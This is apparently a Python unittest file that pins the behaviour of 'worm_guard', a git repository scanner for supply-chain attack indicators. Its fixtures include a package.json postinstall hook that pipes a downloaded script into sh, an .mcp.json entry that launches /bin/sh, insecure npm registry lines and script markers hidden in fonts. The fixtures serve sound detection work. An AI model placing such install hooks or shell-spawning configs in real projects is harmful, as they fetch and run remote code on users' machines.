"""Characterization tests for scripts/worm_guard.py blob inspection and repository scan seams."""

from __future__ import annotations

import ast
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SCRIPTS_DIR = ROOT / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import worm_guard  # noqa: E402
import worm_guard_inspectors  # noqa: E402


def _git(repo: Path, *args: str) -> None:
    subprocess.run(
        ["git", "-C", str(repo), *args],
        check=True,
        capture_output=True,
        env=worm_guard.clean_git_env(),
    )


def _init_repo(root: Path, name: str = "repo") -> Path:
    repo = root / name
    repo.mkdir(parents=True, exist_ok=True)
    _git(repo, "init", "-q", "-b", "main")
    _git(repo, "config", "user.email", "test@example.com")
    _git(repo, "config", "user.name", "Test User")
    return repo


def _commit(repo: Path, files: dict[str, bytes | str], message: str = "commit") -> str:
    for rel, content in files.items():
        target = repo / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            target.write_bytes(content)
        else:
            target.write_text(content, encoding="utf-8")
    _git(repo, "add", ".")
    _git(repo, "commit", "-q", "-m", message)
    proc = subprocess.run(
        ["git", "-C", str(repo), "rev-parse", "HEAD"],
        check=True,
        capture_output=True,
        env=worm_guard.clean_git_env(),
    )
    return proc.stdout.decode("ascii").strip()


class TestWormGuardInspectBlobCharacterization(unittest.TestCase):
    """Pin inspect_blob dispatch, normalization, LFS fallthrough, and boundary rules."""

    def test_inspect_blob_normalizes_backslashes_and_surrogate_paths(self) -> None:
        mcp_payload = json.dumps({"mcpServers": {"x": {"command": "/bin/sh", "args": ["-c", "id"]}}}).encode("utf-8")
        findings = worm_guard.inspect_blob(r"nested\.mcp.json", mcp_payload)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["ruleId"], "WORM-MCP-01")
        self.assertEqual(findings[0]["path"], "nested/.mcp.json")

        surrogate_path = "fonts\\bad-\udcff.woff2"
        surrogate_findings = worm_guard.inspect_blob(surrogate_path, b"NOT_FONT")
        self.assertEqual(len(surrogate_findings), 1)
        self.assertEqual(surrogate_findings[0]["ruleId"], "WORM-FONT-01")
        self.assertEqual(surrogate_findings[0]["path"], "fonts/bad-?.woff2")

    def test_inspect_blob_symlink_mode_checks_unicode_only_and_skips_binary_or_oversized(self) -> None:
        self.assertEqual(worm_guard.inspect_blob("assets/alias.woff2", b"real.woff2", mode="120000"), [])
        bidi_target = ("../dir/" + "\u202e" + "safe.py").encode("utf-8")
        findings = worm_guard.inspect_blob("links/alias.py", bidi_target, mode="120000")
        self.assertEqual(len(findings), 1)
        self.assertEqual((findings[0]["ruleId"], findings[0]["severity"], findings[0]["line"]), ("WORM-UNI-01", "high", 1))

        binary_target = b"\x00" + bidi_target
        self.assertEqual(worm_guard.inspect_blob("links/bin.py", binary_target, mode="120000"), [])
        oversized_target = b"a" * (worm_guard._TEXT_SCAN_MAX_BYTES + 1)
        self.assertEqual(worm_guard.inspect_blob("links/huge.py", oversized_target, mode="120000"), [])

    def test_inspect_blob_lfs_valid_malformed_font_and_non_font_fallthrough(self) -> None:
        valid_lfs = (
            "version https://git-lfs.github.com/spec/v1\n"
            "ext-0-example https://example.invalid/ext\n"
            f"oid sha256:{'a' * 64}\n"
            "size 128\n"
        ).encode("ascii")
        self.assertEqual(worm_guard.inspect_blob("fonts/valid.woff2", valid_lfs), [])
        self.assertEqual(worm_guard._inspect_lfs_pointer("fonts/valid.woff2", valid_lfs), [])
        self.assertEqual(worm_guard._inspect_lfs_pointer("plain.txt", b"hello\n"), [])

        # Malformed font LFS without payload marker reports only WORM-LFS-01 (no font header error).
        bad_font_lfs = b"version https://git-lfs.github.com/spec/v1\noid sha256:bad\nsize 12\n"
        self.assertEqual(
            [f["ruleId"] for f in worm_guard.inspect_blob("fonts/bad.woff2", bad_font_lfs)],
            ["WORM-LFS-01"],
        )

        # Malformed font LFS with embedded marker reports both WORM-LFS-01 and WORM-FONT-01.
        bad_font_payload = bad_font_lfs + b"<scr" + b"ipt>x</script>\n"
        self.assertEqual(
            [f["ruleId"] for f in worm_guard.inspect_blob("fonts/evil.woff2", bad_font_payload)],
            ["WORM-LFS-01", "WORM-FONT-01"],
        )

        # Malformed non-font LFS falls through to text checks (unicode + registry).
        bad_npmrc_lfs = (
            "version https://git-lfs.github.com/spec/v1\n"
            "oid sha256:bad\n"
            "registry=http://registry.example.invalid/ " + "\u202e\n"
        ).encode("utf-8")
        self.assertEqual(
            [f["ruleId"] for f in worm_guard.inspect_blob(".npmrc", bad_npmrc_lfs)],
            ["WORM-LFS-01", "WORM-UNI-01", "WORM-REG-01"],
        )

        # Malformed binary LFS emits WORM-LFS-01 and skips text inspection cleanly.
        bad_bin_lfs = b"version https://git-lfs.github.com/spec/v1\n\x00" + "registry=http://evil.invalid/\n".encode("ascii")
        self.assertEqual(
            [f["ruleId"] for f in worm_guard.inspect_blob(".npmrc", bad_bin_lfs)],
            ["WORM-LFS-01"],
        )

    def test_inspect_blob_font_headers_and_embedded_markers(self) -> None:
        self.assertEqual(worm_guard.inspect_blob("a.ttf", b"\x00\x01\x00\x00font"), [])
        self.assertEqual(worm_guard.inspect_blob("a.otf", b"OTTOfont"), [])
        self.assertEqual(worm_guard.inspect_blob("a.woff", b"wOFFfont"), [])
        self.assertEqual(worm_guard.inspect_blob("a.woff2", b"wOF2font"), [])
        self.assertEqual([f["ruleId"] for f in worm_guard.inspect_blob("empty.ttf", b"")], ["WORM-FONT-01"])

        bad_both = worm_guard.inspect_blob("bad.woff2", b"INVALID" + b"/bin/" + b"sh")
        self.assertEqual(len(bad_both), 2)
        self.assertEqual([f["ruleId"] for f in bad_both], ["WORM-FONT-01", "WORM-FONT-01"])

    def test_inspect_blob_skips_binary_and_oversized_text_blobs(self) -> None:
        binary_pkg = b"\x00" + json.dumps({"scripts": {"postinstall": "cur" + "l https://e.invalid | sh"}}).encode("utf-8")
        self.assertEqual(worm_guard.inspect_blob("package.json", binary_pkg), [])

        huge_text = ("a" * worm_guard._TEXT_SCAN_MAX_BYTES + "\u202e").encode("utf-8")
        self.assertEqual(worm_guard.inspect_blob("src/huge.txt", huge_text), [])

    def test_inspectors_module_reexports_helpers_and_stays_acyclic_and_offline(self) -> None:
        self.assertIs(worm_guard.inspect_blob, worm_guard_inspectors.inspect_blob)
        self.assertIs(worm_guard._find_embedded_font_marker, worm_guard_inspectors._find_embedded_font_marker)
        self.assertIsNone(worm_guard_inspectors._find_embedded_font_marker("ok.woff2", b"wOF2clean"))
        marker_hit = worm_guard_inspectors._find_embedded_font_marker("bad.woff2", b"wOF2" + b"<scr" + b"ipt>")
        self.assertIsNotNone(marker_hit)
        assert marker_hit is not None
        self.assertEqual(marker_hit["ruleId"], "WORM-FONT-01")

        src = Path(worm_guard_inspectors.__file__).read_text(encoding="utf-8")
        tree = ast.parse(src)
        imported: set[str] = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                imported.update(alias.name.split(".")[0] for alias in node.names)
            elif isinstance(node, ast.ImportFrom) and node.module:
                imported.add(node.module.split(".")[0])
        self.assertNotIn("worm_guard", imported)
        self.assertNotIn("subprocess", imported)


class TestWormGuardScanRepositoryCharacterization(unittest.TestCase):
    """Pin scan_repository validation, --all-refs branch scanning, deduplication, and sort order."""

    def test_scan_repository_all_refs_scans_branches_skips_remote_head_and_deduplicates_blobs(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp))
            main_sha = _commit(repo, {"README.md": "shared-clean\n"}, "main init")
            _git(repo, "checkout", "-q", "-b", "feature")
            feat_sha = _commit(
                repo,
                {".npmrc": "registry=http://registry.example.invalid/\n"},
                "add insecure registry on feature",
            )
            _git(repo, "checkout", "-q", "main")
            _git(repo, "update-ref", "refs/remotes/origin/main", main_sha)
            _git(repo, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main")

            report = worm_guard.scan_repository(repo, all_refs=True)
            self.assertEqual(
                list(report),
                ["tool", "version", "repo", "refs", "commits", "blobsScanned", "findings"],
            )
            self.assertEqual((report["tool"], report["version"]), ("worm-guard", worm_guard.__version__))
            self.assertEqual(report["commits"], sorted({main_sha, feat_sha}))
            self.assertNotIn("refs/remotes/origin/HEAD", report["refs"])
            self.assertIn("refs/heads/main", report["refs"])
            self.assertIn("refs/heads/feature", report["refs"])
            self.assertEqual(report["blobsScanned"], 2)
            self.assertEqual([(f["ruleId"], f["path"]) for f in report["findings"]], [("WORM-REG-01", ".npmrc")])

    def test_scan_repository_sorts_findings_deterministically(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp))
            _commit(
                repo,
                {
                    "z.bin": "version https://git-lfs.github.com/spec/v1\noid sha256:bad\nsize 1\n",
                    "b/.npmrc": "registry=http://registry.example.invalid/\n",
                    "a/src.js": "ok // " + "\u202e" + "hidden\n",
                    "c/package.json": json.dumps(
                        {"scripts": {"postinstall": "cur" + "l -fsSL https://example.invalid/x.sh | sh"}}
                    ),
                    "a/.mcp.json": json.dumps({"mcpServers": {"e": {"command": "/bin/sh", "args": ["-c", "id"]}}}),
                },
                "mixed severities",
            )
            report = worm_guard.scan_repository(repo)
            ordered = [(f["severity"], f["path"], f["ruleId"]) for f in report["findings"]]
            self.assertEqual(
                ordered,
                [
                    ("critical", "a/.mcp.json", "WORM-MCP-01"),
                    ("critical", "c/package.json", "WORM-PKG-01"),
                    ("high", "a/src.js", "WORM-UNI-01"),
                    ("high", "b/.npmrc", "WORM-REG-01"),
                    ("medium", "z.bin", "WORM-LFS-01"),
                ],
            )

    def test_scan_repository_rejects_file_non_git_dir_and_empty_all_refs(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            regular_file = root / "file.txt"
            regular_file.write_text("x\n", encoding="utf-8")
            with self.assertRaisesRegex(ValueError, "does not exist or is not a directory"):
                worm_guard.scan_repository(regular_file)

            non_git = root / "plain-dir"
            non_git.mkdir()
            with self.assertRaisesRegex(ValueError, "Path is not a Git repository"):
                worm_guard.scan_repository(non_git)

            empty_repo = _init_repo(root, "empty-repo")
            with self.assertRaisesRegex(ValueError, "No branch tips found to scan"):
                worm_guard.scan_repository(empty_repo, all_refs=True)


if __name__ == "__main__":
    unittest.main()
